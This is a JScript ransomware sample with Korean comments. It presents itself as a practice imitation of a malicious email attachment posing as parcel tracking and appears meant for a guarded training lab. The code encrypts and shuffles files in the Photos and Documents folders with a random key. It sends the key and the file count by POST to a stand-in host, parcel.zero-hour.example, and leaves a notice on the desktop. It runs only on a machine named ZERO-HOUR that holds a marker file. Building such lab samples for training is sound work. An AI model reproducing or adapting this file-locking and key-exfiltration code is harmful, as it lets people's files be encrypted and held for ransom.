// 견본: 택배 조회인 척하면서 사진과 문서를 잠그는 스크립트. 메일에 붙어 오는 악성 .js의 뼈대만 흉내 낸 연습용이다.
// 가짜 PC 밖에서는 움직이지 않는다. 컴퓨터 이름과 표지 파일이 모두 맞아야 하고, C:\Zero-Hour\ 밖은 건드리지 않는다.
// 섞는 방법은 일부러 약하게 만든 장난감이고, 퍼지거나 숨는 기능은 없다. 보내는 곳(.example)은 진짜 인터넷에 있을 수 없는 이름이다.
var HOME = 'C:\\Zero-Hour\\';
var fso = new ActiveXObject('Scripting.FileSystemObject');
var shell = new ActiveXObject('WScript.Shell');

function isFakePc() {
  var mark = HOME + 'FAKE-PC.txt';
  if (new ActiveXObject('WScript.Network').ComputerName != 'ZERO-HOUR' || !fso.FileExists(mark)) return false;
  var f = fso.OpenTextFile(mark), text = f.ReadAll();
  f.Close();
  return text == 'This is the Zero-Hour fake PC. Nothing here is real.';
}

// 스크립트는 바이트를 바로 못 다뤄서 한 바이트를 글자 하나로 읽는다
function openStream() {
  var s = new ActiveXObject('ADODB.Stream');
  s.Type = 2;
  s.Charset = 'x-user-defined';
  s.Open();
  return s;
}
function readBytes(path) {
  var s = openStream();
  s.LoadFromFile(path);
  var text = s.ReadText();
  s.Close();
  return text;
}
function writeBytes(path, text) {
  var s = openStream();
  s.WriteText(text);
  s.SaveToFile(path, 2);
  s.Close();
}

function makeKey() {
  var key = [];
  for (var i = 0; i < 16; i++) key.push(Math.floor(Math.random() * 256));
  return key;
}
// 열쇠와 내용을 섞는 곳
function mixBytes(text, key) {
  var out = [];
  for (var i = 0; i < text.length; i++) {
    var b = (text.charCodeAt(i) & 255) ^ key[i % key.length];
    out.push(String.fromCharCode(b > 127 ? b | 0xf700 : b));
  }
  return out.join('');
}
// 뒤쪽은 토막 내어 차례만 바꾼다. 한 글자씩 섞으면 스크립트로는 너무 느리다
function shuffle(text, key) {
  var parts = text.match(/[\s\S]{1,311}/g) || [];
  for (var i = parts.length - 1, r = 7; i > 0; i--) {
    r = (r * 31 + key[i % key.length]) % 65521;
    var j = r % (i + 1), t = parts[i];
    parts[i] = parts[j];
    parts[j] = t;
  }
  return parts.join('');
}
function lockFolder(folder, key) {
  var count = 0;
  for (var e = new Enumerator(fso.GetFolder(folder).Files); !e.atEnd(); e.moveNext()) {
    var path = e.item().Path, text = readBytes(path);
    writeBytes(path, mixBytes(text.substr(0, 1200), key) + shuffle(text.substr(1200), key));
    count++;
  }
  return count;
}
function report(key, count) {
  var http = new ActiveXObject('MSXML2.XMLHTTP');
  http.open('POST', 'http://parcel.zero-hour.example/new', false);
  http.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  http.send('key=' + key.join('-') + '&files=' + count);
}

if (isFakePc()) {
  var key = makeKey();
  var count = lockFolder(HOME + 'Photos', key) + lockFolder(HOME + 'Documents', key);
  try { report(key, count); } catch (e) { }
  var note = HOME + 'Desktop\\배송 안내.txt', f = fso.CreateTextFile(note, true);
  f.WriteLine('파일 ' + count + '개를 잠갔습니다.');
  f.WriteLine('이것은 Zero-Hour의 연습용 견본입니다. 진짜가 아닙니다.');
  f.Close();
  shell.Run('notepad.exe "' + note + '"');
} else {
  WScript.Echo('이 스크립트는 Zero-Hour의 가짜 PC에서만 움직이는 연습용 견본입니다.\n아무 일도 하지 않고 끝냅니다.');
}
